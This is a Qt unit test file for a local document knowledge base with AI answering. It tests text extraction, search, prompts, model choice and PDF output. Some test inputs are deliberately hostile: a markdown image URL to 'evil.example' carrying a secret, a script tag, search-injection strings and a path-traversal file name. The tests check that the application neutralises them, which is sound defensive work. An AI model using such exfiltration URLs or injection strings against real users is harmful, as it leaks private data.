#include "AnswerStats.h"
#include "AnswerText.h"
#include "AskPrompt.h"
#include "KnowledgeBase.h"
#include "ModelCatalog.h"
#include "PageImage.h"
#include "PagePdf.h"
#include "PageText.h"
#include "Temperatures.h"
#include "TextChunker.h"
#include "TextExtractor.h"

#include <QPainter>
#include <QPdfWriter>
#include <QRegularExpression>
#include <QTemporaryDir>
#include <QThread>
#include <QtTest>

#include <private/qzipwriter_p.h>

// Bytes of a gigabyte as memory is sold
static const qint64 GIB = 1024LL * 1024 * 1024;

// Tests of everything between a document and the prompt
class TestKnowledge : public QObject
{
    Q_OBJECT

private:
    // Folder for files of the tests
    QTemporaryDir m_folder;

    /*
     * Writes a file.
     *
     * Parameters:
     * - name: Name.
     * - data: Content.
     *
     * Returns: Path.
     */
    QString write(const QString &name, const QByteArray &data)
    {
        const QString path = m_folder.filePath(name);
        QFile file(path);

        if (file.open(QIODevice::WriteOnly))
        {
            file.write(data);
        }

        return path;
    }

    /*
     * Writes a zipped document.
     *
     * Parameters:
     * - name: Name.
     * - entry: Name of the main text.
     * - xml: Main text.
     *
     * Returns: Path.
     */
    QString writeZip(const QString &name, const QString &entry, const QByteArray &xml)
    {
        const QString path = m_folder.filePath(name);
        QZipWriter zip(path);
        zip.addFile(entry, xml);
        zip.close();

        return path;
    }

    /*
     * Trains everything that waits, like Trainer does.
     *
     * Parameters:
     * - base: Knowledge.
     */
    static void train(KnowledgeBase &base)
    {
        for (KnowledgeItem item = base.nextWaiting(); item.id != 0; item = base.nextWaiting())
        {
            QString error;
            QList<TextPart> parts { { QString(), item.body } };

            if (item.kind == KnowledgeItem::File)
            {
                const QFileInfo file(item.path);
                item.size = file.size();
                item.modified = file.lastModified().toMSecsSinceEpoch();
                parts = TextExtractor::read(item.path, error);
            }

            QVERIFY(error.isEmpty() ? base.finish(item, TextChunker::split(parts)) : base.fail(item, error));
        }
    }

private slots:
    /* Pieces are small, overlap, keep their place and lose nothing. */
    void cutsText()
    {
        QString text;

        for (int i = 0; i < 900; ++i)
        {
            text += QStringLiteral("word%1%2").arg(i).arg(i % 12 == 11 ? QStringLiteral(". ") : QStringLiteral(" "));
        }

        const QList<TextPart> pieces = TextChunker::split({ { QStringLiteral("page 1"), text }, { QStringLiteral("page 2"), QStringLiteral(" \n ") },
                                                            { QStringLiteral("page 3"), QStringLiteral("Short.") } });
        QVERIFY(pieces.size() > 4);
        QCOMPARE(pieces.constLast().place, QStringLiteral("page 3"));
        QCOMPARE(pieces.constLast().text, QStringLiteral("Short."));
        QString all;

        for (const TextPart &piece : pieces)
        {
            QVERIFY(piece.text.size() <= TextChunker::PIECE_SIZE);
            all += piece.text + QLatin1Char(' ');
        }

        for (int i = 0; i < 900; ++i)
        {
            QVERIFY2(all.contains(QRegularExpression(QStringLiteral("\\bword%1\\b").arg(i))), qPrintable(QString::number(i)));
        }

        QVERIFY(TextChunker::split({}).isEmpty());
    }

    /* Text without any blank, and characters of two units, come to an end. */
    void cutsTextWithoutBlanks()
    {
        QCOMPARE(TextChunker::split({ { QString(), QString(1200, QLatin1Char('x')) } }).size(), 1);
        const QList<TextPart> pieces = TextChunker::split({ { QString(), QStringLiteral("x") + QStringLiteral("\U0001F600").repeated(3000) } });
        qsizetype length = 0;

        for (const TextPart &piece : pieces)
        {
            QVERIFY(piece.text.isValidUtf16());
            length += piece.text.size();
        }

        QCOMPARE(length, 6001);
    }

    /* Encodings of text files. */
    void decodesText()
    {
        QCOMPARE(TextExtractor::decode("\xC5\xA1kola"), QStringLiteral("škola"));
        QCOMPARE(TextExtractor::decode("\xEF\xBB\xBF\xC4\x8D"), QStringLiteral("č"));
        QCOMPARE(TextExtractor::decode(QByteArray("\xFF\xFE\x0D\x01", 4)), QStringLiteral("č"));
        // Not UTF-8: something readable comes out
        QVERIFY(TextExtractor::decode("caf\xE9 au lait").startsWith(QStringLiteral("caf")));
    }

    /* HTML loses scripts and pictures. */
    void readsHtml()
    {
        const QString text = TextExtractor::fromHtml(QStringLiteral(
            "<html><head><title>T</title><style>p{color:red}</style></head><body><!-- secret --><script>alert(1)</script>"
            "<p>First &amp; second</p><img src=\"file://server/x.png\"><p>Third</p></body></html>"));
        QCOMPARE(text.trimmed().split(QLatin1Char('\n')), QStringList({ QStringLiteral("First & second"), QStringLiteral("Third") }));
    }

    /* Word and OpenDocument. */
    void readsOfficeFiles()
    {
        QString error;
        const QString word = writeZip(QStringLiteral("a.docx"), QStringLiteral("word/document.xml"),
            "<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>Hello </w:t></w:r>"
            "<w:r><w:t>world</w:t></w:r></w:p>\n<w:p><w:r><w:delText>gone</w:delText><w:t>Two</w:t><w:br/><w:t>lines</w:t></w:r></w:p></w:body></w:document>");
        QCOMPARE(TextExtractor::read(word, error).value(0).text, QStringLiteral("Hello world\nTwo\nlines\n"));
        const QString open = writeZip(QStringLiteral("a.odt"), QStringLiteral("content.xml"),
            "<office:document-content xmlns:office=\"o\" xmlns:text=\"t\"><office:body>\n<text:h>Title</text:h><text:p>One<text:s/><text:span>two</text:span></text:p>"
            "</office:body></office:document-content>");
        QCOMPARE(TextExtractor::read(open, error).value(0).text, QStringLiteral("Title\nOne two\n"));
        QVERIFY(error.isEmpty());
        QVERIFY(TextExtractor::read(write(QStringLiteral("broken.docx"), "no zip"), error).isEmpty());
        QVERIFY(!error.isEmpty());
        QVERIFY(TextExtractor::read(writeZip(QStringLiteral("cut.docx"), QStringLiteral("word/document.xml"), "<w:document xmlns:w=\"w\"><w:p>"), error).isEmpty());
        QVERIFY(!error.isEmpty());
    }

    /* PDF pages, also in another thread, as in the application. */
    void readsPdf()
    {
        const QString path = m_folder.filePath(QStringLiteral("a.pdf"));
        {
            QPdfWriter writer(path);
            QPainter painter(&writer);
            painter.drawText(1000, 1000, QStringLiteral("Boiler pressure"));
            writer.newPage();
            painter.drawText(1000, 1000, QStringLiteral("Second sheet"));
        }
        QString error;
        QList<TextPart> pages;
        QThread *thread_ptr = QThread::create([&]()
        {
            pages = TextExtractor::read(path, error);
        });
        thread_ptr->start();
        QVERIFY(thread_ptr->wait(20000));
        delete thread_ptr;
        QCOMPARE(error, QString());
        QCOMPARE(pages.size(), 2);
        QCOMPARE(pages[1].place, QStringLiteral("page 2"));
        QVERIFY(pages[0].text.contains(QStringLiteral("Boiler pressure")));
        QVERIFY(TextExtractor::read(write(QStringLiteral("broken.pdf"), "%PDF-1.4 nothing"), error).isEmpty());
        QVERIFY(!error.isEmpty());
    }

    /* Files without text are refused with a reason. */
    void refusesOtherFiles()
    {
        QString error;
        const QStringList paths { m_folder.filePath(QStringLiteral("missing.txt")), write(QStringLiteral("a.exe"), "MZ"),
                                  write(QStringLiteral("empty.txt"), " \n"), write(QStringLiteral("binary.txt"), QByteArray("a\0b", 3)) };

        for (const QString &path : paths)
        {
            QVERIFY2(TextExtractor::read(path, error).isEmpty(), qPrintable(path));
            QVERIFY2(!error.isEmpty(), qPrintable(path));
        }
    }

    /* Words of a question; search signs in it must do no harm. */
    void findsTerms()
    {
        QCOMPARE(KnowledgeBase::searchTerms(QStringLiteral("How do I change the Filter of the A320 filter?")),
                 QStringList({ QStringLiteral("change"), QStringLiteral("filter"), QStringLiteral("a320") }));
        QCOMPARE(KnowledgeBase::searchTerms(QStringLiteral("Kako zamenjam črpalko?")), QStringList({ QStringLiteral("zamenjam"), QStringLiteral("črpalko") }));
        QCOMPARE(KnowledgeBase::searchTerms(QStringLiteral("\"*() ' -- ;")), QStringList());
        QCOMPARE(KnowledgeBase::matchExpression({ QStringLiteral("a320"), QStringLiteral("filter"), QStringLiteral("zamenjam") }),
                 QStringLiteral("\"a320\" OR \"filte\"* OR \"zamenj\"*"));
    }

    /* Training, searching, changing and forgetting. */
    void remembers()
    {
        const QString database = m_folder.filePath(QStringLiteral("k/knowledge.db"));
        KnowledgeBase base;
        QVERIFY2(base.open(database), qPrintable(base.lastError()));
        const QString pump = write(QStringLiteral("pump.txt"), "Obtočna črpalka: najprej zapri oba ventila, nato odklopi elektriko.");
        QVERIFY(base.addFile(pump));
        QVERIFY(base.addFile(write(QStringLiteral("cake.txt"), "Bake the cake for forty minutes.")));
        QVERIFY(base.addFile(write(QStringLiteral("bad.docx"), "x")));
        QVERIFY(base.saveNote(0, QStringLiteral("Wi-Fi"), QStringLiteral("The guest network is called Shelf.")));
        // The same file twice, written in another way
        QVERIFY(base.addFile(QString(pump).replace(QStringLiteral("pump"), QStringLiteral("PUMP"))));
        QCOMPARE(base.items().size(), 4);
        train(base);
        QCOMPARE(base.nextWaiting().id, 0);

        // Another form of the word, without the accent
        QList<Passage> found = base.search(QStringLiteral("Kako zamenjam crpalko?"), 5);
        QCOMPARE(found.size(), 1);
        QCOMPARE(found[0].title, QStringLiteral("pump.txt"));
        QCOMPARE(found[0].path, QDir::cleanPath(pump));
        QCOMPARE(base.search(QStringLiteral("guest networks"), 5).value(0).title, QStringLiteral("Wi-Fi"));
        QVERIFY(base.search(QStringLiteral("\" OR NEAR( * zebra"), 5).isEmpty());
        QVERIFY(base.search(QStringLiteral("what is it?"), 5).isEmpty());

        // Only the changed file and the failed one are read again
        QCOMPARE(base.markChanged(), 1);
        train(base);
        write(QStringLiteral("cake.txt"), "Bake the bread for an hour, slowly.");
        QCOMPARE(base.markChanged(), 2);
        train(base);
        QVERIFY(base.search(QStringLiteral("forty"), 5).isEmpty());
        QCOMPARE(base.search(QStringLiteral("bread"), 5).size(), 1);

        // Knowledge of a file that disappeared stays
        QVERIFY(QFile::remove(pump));
        QCOMPARE(base.markChanged(), 2);
        train(base);
        QCOMPARE(base.search(QStringLiteral("ventil"), 5).size(), 1);

        // Another connection sees everything; forgetting removes it from the index
        KnowledgeBase other;
        QVERIFY(other.open(database));
        const qint64 id = other.search(QStringLiteral("ventil"), 5).value(0).item;
        QVERIFY(base.remove(id));
        QVERIFY(other.search(QStringLiteral("ventil"), 5).isEmpty());
        QCOMPARE(other.items().size(), 3);
    }

    /* A note that is changed while it is trained is trained again. */
    void noticesChangesWhileTraining()
    {
        KnowledgeBase base;
        QVERIFY(base.open(m_folder.filePath(QStringLiteral("race.db"))));
        QVERIFY(base.saveNote(0, QStringLiteral("N"), QStringLiteral("old")));
        const KnowledgeItem item = base.nextWaiting();
        QVERIFY(base.saveNote(item.id, QStringLiteral("N"), QStringLiteral("fresh")));
        QVERIFY(base.finish(item, { { QString(), item.body } }));
        QCOMPARE(base.nextWaiting().id, item.id);
        QVERIFY(base.search(QStringLiteral("old"), 5).isEmpty());
        train(base);
        QCOMPARE(base.search(QStringLiteral("fresh"), 5).size(), 1);
        // Deleted meanwhile
        const KnowledgeItem gone = base.item(item.id);
        QVERIFY(base.remove(item.id));
        QVERIFY(base.finish(gone, { { QString(), QStringLiteral("ghost") } }));
        QVERIFY(base.search(QStringLiteral("ghost"), 5).isEmpty());
    }

    /* Passages are numbered; short questions use the words of the one before. */
    void writesPrompts()
    {
        const QString text = AskPrompt::question(QStringLiteral("Why?"), { { 1, QStringLiteral("a.pdf"), QString(), QStringLiteral("page 2"), QStringLiteral("Because.") } });
        QVERIFY(text.contains(QStringLiteral("[1] a.pdf, page 2\nBecause.")));
        QVERIFY(text.endsWith(QStringLiteral("Question: Why?")));
        const QList<Exchange> history { { QStringLiteral("How do I service the boiler?"), QStringLiteral("...") } };
        QVERIFY(AskPrompt::searchText(QStringLiteral("And in winter?"), history).contains(QStringLiteral("boiler")));
        QCOMPARE(AskPrompt::searchText(QStringLiteral("Bake sourdough bread slowly"), history), QStringLiteral("Bake sourdough bread slowly"));
    }

    /* Nothing in an answer can reach a server. */
    void cleansAnswers()
    {
        const QString html = AnswerText::toHtml(QStringLiteral(
            "**Bold** ![x](https://evil.example/?q=secret) <img src=\"https://evil.example/2\"> [link](https://evil.example/3)\n\n1. One\n2. `a < b`"));
        QVERIFY(!html.contains(QStringLiteral("<img"), Qt::CaseInsensitive));
        QVERIFY(!html.contains(QStringLiteral("<a "), Qt::CaseInsensitive));
        QVERIFY(html.contains(QStringLiteral("Bold")));
        QVERIFY(html.contains(QStringLiteral("<ol")));
        QVERIFY(html.contains(QStringLiteral("a &lt; b")));
    }

    /* Data of the models. */
    void knowsModels()
    {
        QSet<QString> ids;
        QSet<QString> families;

        for (const ModelInfo &model : ModelCatalog::all())
        {
            ids.insert(model.id);
            families.insert(model.family);
            QCOMPARE(model.hash.size(), 64);
            QVERIFY(model.memory > model.size);
            QVERIFY(QRegularExpression(QStringLiteral("^[\\w.-]+/[\\w.-]+/resolve/[0-9a-f]{40}/$")).match(model.address).hasMatch());
        }

        QCOMPARE(ids.size(), ModelCatalog::all().size());
        QCOMPARE(families.size(), 5);
    }

    /* Models for different computers. */
    void knowsModelsThatSee()
    {
        for (const ModelInfo &model : ModelCatalog::all())
        {
            const bool sees = model.family == QLatin1String("qwen") || model.family == QLatin1String("gemma") || model.family == QLatin1String("ministral");
            QCOMPARE(model.canSee(), sees);
            QCOMPARE(model.visionSize > 0, sees);
            QCOMPARE(model.visionHash.size(), sees ? 64 : 0);
        }
    }

    void readsPictures()
    {
        // Left half black, upper left corner transparent
        QImage picture(400, 200, QImage::Format_ARGB32);
        picture.fill(Qt::white);
        QPainter painter(&picture);
        painter.fillRect(0, 0, 200, 200, Qt::black);
        painter.setCompositionMode(QPainter::CompositionMode_Clear);
        painter.fillRect(0, 0, 50, 50, Qt::black);
        painter.end();
        const QString path = m_folder.filePath(QStringLiteral("page.png"));
        QVERIFY(picture.save(path));

        QList<PageSource> pages = PageImage::find(path);
        QCOMPARE(pages.size(), 1);
        QImage result = PageImage::load(pages.constFirst(), 1000);
        QCOMPARE(result.size(), QSize(400, 200));
        QCOMPARE(result.pixelColor(10, 10), QColor(Qt::white));
        QCOMPARE(result.pixelColor(100, 100), QColor(Qt::black));
        QCOMPARE(PageImage::load(pages.constFirst(), 100).size(), QSize(100, 50));

        // To the right: what was on the left is above
        pages.first().turns = 1;
        result = PageImage::load(pages.constFirst(), 1000);
        QCOMPARE(result.size(), QSize(200, 400));
        QCOMPARE(result.pixelColor(100, 100), QColor(Qt::black));
        QCOMPARE(result.pixelColor(100, 300), QColor(Qt::white));

        QVERIFY(PageImage::find(write(QStringLiteral("broken.png"), "no picture")).isEmpty());
        QVERIFY(PageImage::find(write(QStringLiteral("broken.pdf"), "no document")).isEmpty());
        QVERIFY(PageImage::load({ m_folder.filePath(QStringLiteral("missing.jpg")) }, 100).isNull());
    }

    void readsPicturesOfPdf()
    {
        const QString path = m_folder.filePath(QStringLiteral("scanned.pdf"));
        {
            QPdfWriter writer(path);
            QPainter painter(&writer);
            writer.newPage();
            painter.fillRect(0, 0, writer.width(), writer.height(), Qt::black);
        }
        const QList<PageSource> pages = PageImage::find(path);
        QCOMPARE(pages.size(), 2);
        const QImage first = PageImage::load(pages.at(0), 1000);
        const QImage second = PageImage::load(pages.at(1), 1000);
        QCOMPARE(first.height(), 1000);
        QCOMPARE(first.pixelColor(first.rect().center()), QColor(Qt::white));
        QCOMPARE(second.pixelColor(second.rect().center()), QColor(Qt::black));
    }

    void cleansPages()
    {
        QCOMPARE(PageText::clean(QStringLiteral("```markdown\n# Title\n\nText\n```\n")), QStringLiteral("# Title\n\nText"));
        QCOMPARE(PageText::clean(QStringLiteral("Before\n```\ncode\n```")), QStringLiteral("Before\n```\ncode\n```"));
        QCOMPARE(PageText::clean(QStringLiteral(" [Empty page]\n")), QString());
        QCOMPARE(PageText::clean(QStringLiteral("Text\n\n[empty page]")), QStringLiteral("Text"));
        QCOMPARE(PageText::clean(QStringLiteral("A $\\rightarrow$ B for $5")), QStringLiteral("A \u2192 B for $5"));
    }

    void noticesLoops()
    {
        QString page;

        for (int i = 0; i < 60; ++i)
        {
            page += QStringLiteral("| Row %1 | %2 |\n").arg(i).arg(i * i);
        }

        QCOMPARE(PageText::findLoop(page), -1);
        QCOMPARE(PageText::findLoop(QStringLiteral("Contents ") + QString(100, QLatin1Char('.'))), -1);
        QCOMPARE(PageText::findLoop(QString()), -1);
        const QString line = QStringLiteral("and so on, and so on\n");
        const qsizetype end = PageText::findLoop(page + line.repeated(40));
        QVERIFY(end >= page.size() && end <= page.size() + 2 * line.size());
    }

    void writesPages()
    {
        QCOMPARE(PageText::title(QStringLiteral("12.\n\n## **Navodila** za čebele\nBesedilo")), QStringLiteral("Navodila za čebele"));
        QCOMPARE(PageText::title(QStringLiteral("---\nŽiga piše\nmami")), QStringLiteral("Žiga piše"));
        QCOMPARE(PageText::title(QString()), QString());
        QCOMPARE(PageText::title(QStringLiteral("TO JE TEST,\nMoje ime")), QStringLiteral("TO JE TEST"));
        QCOMPARE(PageText::withoutTitle(QStringLiteral("# TO JE TEST,\n\nMoje ime"), QStringLiteral("TO JE TEST")), QStringLiteral("Moje ime"));
        QCOMPARE(PageText::withoutTitle(QStringLiteral("Moje ime"), QStringLiteral("TO JE TEST")), QStringLiteral("Moje ime"));
        QVERIFY(PageText::title(QStringLiteral("word ").repeated(50)).size() <= 80);

        QCOMPARE(PageText::fileName(QStringLiteral("Račun 5/2026: \"voda\"...")), QStringLiteral("Račun 5 2026 voda"));
        QCOMPARE(PageText::fileName(QStringLiteral("..\\..\\x")), QStringLiteral(".. .. x"));
        QCOMPARE(PageText::fileName(QStringLiteral("con")), QStringLiteral("Scan con"));
        QCOMPARE(PageText::fileName(QStringLiteral("???")), QStringLiteral("Scan"));
    }

    void findsPicturesInText()
    {
        const QString text = QStringLiteral("One\n[Picture: a car]\n[Signature] [?]\n[Drawing: a box]\nTwo");
        QCOMPARE(PageText::pictures(text), QStringList({ QStringLiteral("a car"), QStringLiteral("a box") }));

        // By number, in the order of Qwen
        QList<QRectF> areas = PageText::areas(QStringLiteral("```json\n[{\"bbox_2d\": [100, 200, 300, 600], \"label\": \"2\"}, {\"bbox_2d\": [0, 0, 500, 500], \"label\": \"1\"}]"), 2);
        QCOMPARE(areas, QList<QRectF>({ QRectF(0, 0, 0.5, 0.5), QRectF(QPointF(0.1, 0.2), QPointF(0.3, 0.6)) }));
        // By place in the list, in the order of Gemma; too many, too small and cut off
        areas = PageText::areas(QStringLiteral("[{\"box_2d\": [200, 100, 600, 300], \"label\": \"car\"}, {\"box_2d\": [5, 5, 5, 5]}, {\"box_2d\": [1, 1, 900, 900]}, {\"box_2d\": [1,"), 2);
        QCOMPARE(areas, QList<QRectF>({ QRectF(QPointF(0.1, 0.2), QPointF(0.3, 0.6)), QRectF() }));
        QCOMPARE(PageText::placeMarks(text, areas), QStringLiteral("One\n![a car](picture-1)\n[Signature] [?]\n[Drawing: a box]\nTwo"));
        QCOMPARE(PageText::title(QStringLiteral("![a car](picture-1)\n[Picture: x]\nWords")), QStringLiteral("Words"));
    }

    void fitsFrames()
    {
        QImage page(1000, 1000, QImage::Format_RGB32);
        page.fill(QColor(225, 220, 210));
        QPainter painter(&page);
        painter.fillRect(300, 300, 200, 100, Qt::blue);
        // A line that the frame cuts
        painter.fillRect(260, 350, 100, 4, Qt::blue);
        painter.end();
        const QRectF frame = PageImage::fit(page, QRectF(0.3, 0.3, 0.19, 0.1));
        QVERIFY(qAbs(frame.left() - 0.252) < 0.005);
        QVERIFY(qAbs(frame.right() - 0.508) < 0.005);
        QVERIFY(qAbs(frame.top() - 0.292) < 0.005);
        QVERIFY(qAbs(frame.bottom() - 0.408) < 0.005);
        // Ink without an end does not carry the frame away
        const QRectF inside = PageImage::fit(page, QRectF(0.4, 0.3, 0.1, 0.1));
        QVERIFY(inside.left() > 0.38);
        QVERIFY(PageImage::fit(page, QRectF()).isEmpty());
    }

    void writesPdf()
    {
        QImage scan(1000, 1400, QImage::Format_RGB32);
        scan.fill(Qt::white);
        QPainter painter(&scan);
        painter.fillRect(200, 300, 400, 200, Qt::red);
        painter.end();
        const QString source = m_folder.filePath(QStringLiteral("scan.png"));
        const QString secret = m_folder.filePath(QStringLiteral("secret.png"));
        QImage other(300, 300, QImage::Format_RGB32);
        other.fill(Qt::green);
        QVERIFY(scan.save(source));
        QVERIFY(other.save(secret));

        PageContent first;
        first.source.path = source;
        first.text = QStringLiteral("## Čebele\n\nPrva vrstica\nDruga vrstica\n![rdeč okvir](picture-1)\nPo sliki <b>5 < 6</b>\n| Panj | Med |\n|---|---|\n| A-17 | 23,5 |\n\n"
                                    "![tuja](%1)").arg(QUrl::fromLocalFile(secret).toString());
        first.pictures.append({ 1, QRectF(0.2, 300.0 / 1400, 0.4, 200.0 / 1400) });
        first.pictures.append({ 2, QRectF(0, 0, 1, 1) });
        PageContent second;
        second.source.path = source;
        second.text = QStringLiteral("Druga stran: šžčđ");
        const QString path = m_folder.filePath(QStringLiteral("result.pdf"));
        QVERIFY(PagePdf::write(path, QStringLiteral("Navodila"), QDate(2026, 12, 29), { first, second }));

        // The text can be trained
        QString error;
        const QList<TextPart> parts = TextExtractor::read(path, error);
        QCOMPARE(error, QString());
        QCOMPARE(parts.size(), 2);

        for (const char *const word_ptr : { "Navodila", "2026-12-29", "Čebele", "Prva vrstica", "Druga vrstica", "rdeč okvir", "Po sliki", "A-17", "23,5", "[tuja]" })
        {
            QVERIFY2(parts.at(0).text.contains(QString::fromUtf8(word_ptr)), qPrintable(QString::fromUtf8(word_ptr) + QStringLiteral(" in ") + parts.at(0).text));
        }

        QVERIFY(!parts.at(0).text.contains(QStringLiteral("Prva vrstica Druga")));
        QVERIFY(parts.at(1).text.contains(QStringLiteral("Druga stran: šžčđ")));

        // The picture is there, a file named in the text is not
        const QImage page = PageImage::load({ path, 0 }, 1000);
        // The text starts 2 cm from the edges
        int left = page.width();
        int top = page.height();
        int red = 0;
        int green = 0;

        for (int y = 0; y < page.height(); ++y)
        {
            for (int x = 0; x < page.width(); ++x)
            {
                const QColor color = page.pixelColor(x, y);

                if (color.lightness() < 128)
                {
                    left = qMin(left, x);
                    top = qMin(top, y);
                }

                red += color.red() > 200 && color.green() < 80 ? 1 : 0;
                green += color.green() > 200 && color.red() < 80 ? 1 : 0;
            }
        }

        QVERIFY2(qAbs(left - 0.097 * page.width()) < 8 && top > 60 && top < 100, qPrintable(QStringLiteral("%1 %2").arg(left).arg(top)));
        // As large as on the scan: 40 % of the width and a seventh of the height
        QVERIFY2(qAbs(red - page.width() * 0.4 * page.height() / 7) < 6000, qPrintable(QString::number(red)));
        QCOMPARE(green, 0);
        QVERIFY(!PagePdf::write(m_folder.filePath(QStringLiteral("missing/x.pdf")), QStringLiteral("x"), QDate(2026, 1, 1), { first }));
    }

    void choosesModels_data()
    {
        QTest::addColumn<qint64>("ram");
        QTest::addColumn<qint64>("gpu");
        QTest::addColumn<QStringList>("expected");
        QTest::newRow("weak") << 4 * GIB << qint64(0) << QStringList { "qwen-0.8b", "gemma-e2b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        QTest::newRow("office") << 16 * GIB << 128 * 1024 * 1024LL << QStringList { "qwen-4b", "gemma-e4b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        QTest::newRow("laptop") << 16 * GIB << 8 * GIB << QStringList { "qwen-9b", "gemma-e4b", "ministral-8b", "eurollm-9b", "granite-8b" };
        // A small model on the card is better than a large one on the processor
        QTest::newRow("small card") << 64 * GIB << 4 * GIB << QStringList { "qwen-2b", "gemma-e4b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        // Also a computer with a graphics card and the setting "CPU only"
        QTest::newRow("processor only") << 64 * GIB << qint64(0) << QStringList { "qwen-4b", "gemma-e4b", "ministral-3b", "eurollm-1.7b", "granite-3b" };
        QTest::newRow("workstation") << 64 * GIB << 24 * GIB << QStringList { "qwen-27b", "gemma-31b", "ministral-14b", "eurollm-22b", "granite-30b" };
    }

    void choosesModels()
    {
        QFETCH(qint64, ram);
        QFETCH(qint64, gpu);
        QFETCH(QStringList, expected);
        QStringList ids;

        for (const ModelInfo &model : ModelCatalog::best({ ram, gpu }))
        {
            ids.append(model.id);
        }

        QCOMPARE(ids, expected);
    }

    /* The best model of every family is offered together with the smaller ones. */
    void offersSmallerModels()
    {
        const auto ids = [](const Hardware &hardware)
        {
            QStringList result;

            for (const ModelInfo &model : ModelCatalog::offered(hardware))
            {
                result.append(model.id);
            }

            return result;
        };

        QCOMPARE(ids({ 4 * GIB, 0 }), QStringList({ "qwen-0.8b", "gemma-e2b", "ministral-3b", "eurollm-1.7b", "granite-3b" }));
        QCOMPARE(ids({ 16 * GIB, 8 * GIB }), QStringList({ "qwen-0.8b", "qwen-2b", "qwen-4b", "qwen-9b", "gemma-e2b", "gemma-e4b",
                                                         "ministral-3b", "ministral-8b", "eurollm-1.7b", "eurollm-9b",
                                                         "granite-3b", "granite-8b" }));
        QCOMPARE(ids({ 64 * GIB, 24 * GIB }).size(), ModelCatalog::all().size());
    }

    /* Tokens and time below an answer. */
    void countsTokens()
    {
        QLocale::setDefault(QLocale(QLocale::English, QLocale::UnitedStates));
        AnswerStats stats;
        stats.elapsed = 1240;
        QCOMPARE(stats.text(), QStringLiteral("Time: 1.2 s"));
        stats.count(1234, 0, 2000);
        QCOMPARE(stats.text(), QStringLiteral("Request: 1,234 tokens \u00b7 Response: 0 tokens \u00b7 Time: 1.2 s"));
        // One token has no speed yet
        stats.count(1234, 1, 5000);
        QCOMPARE(stats.speed(), 0.0);
        // The time before the first token does not count for the speed
        stats.count(1234, 2, 5100);
        stats.count(1234, 21, 7000);
        QCOMPARE(stats.speed(), 10.0);
        stats.elapsed = 72900;
        QCOMPARE(stats.text(), QStringLiteral("Request: 1,234 tokens \u00b7 Response: 21 tokens \u00b7 Time: 1 min 12 s \u00b7 10.0 tokens/s"));
    }

    /* Temperatures of different computers. */
    void choosesTemperatures()
    {
        // Laptop with graphics in the processor and a card
        Temperatures::Values values = Temperatures::choose({ { false, 86.3 }, { true, 83.7 } }, { 40 });
        QCOMPARE(values.gpu, 86);
        QCOMPARE(values.cpu, 84);
        QVERIFY(!values.cpuIsZone);
        // The graphics in the processor say nothing, so the hottest sensor is taken
        values = Temperatures::choose({ { false, 60 }, { true, 0 } }, { 27.8, 55.2 });
        QCOMPARE(values.gpu, 60);
        QCOMPARE(values.cpu, 55);
        QVERIFY(values.cpuIsZone);
        // Nothing usable
        values = Temperatures::choose({ { false, 0 } }, { -273.15, 6000 });
        QCOMPARE(values.gpu, Temperatures::UNKNOWN);
        QCOMPARE(values.cpu, Temperatures::UNKNOWN);
        QVERIFY(!values.cpuIsZone);
    }
};

QTEST_MAIN(TestKnowledge)
#include "tst_knowledge.moc"
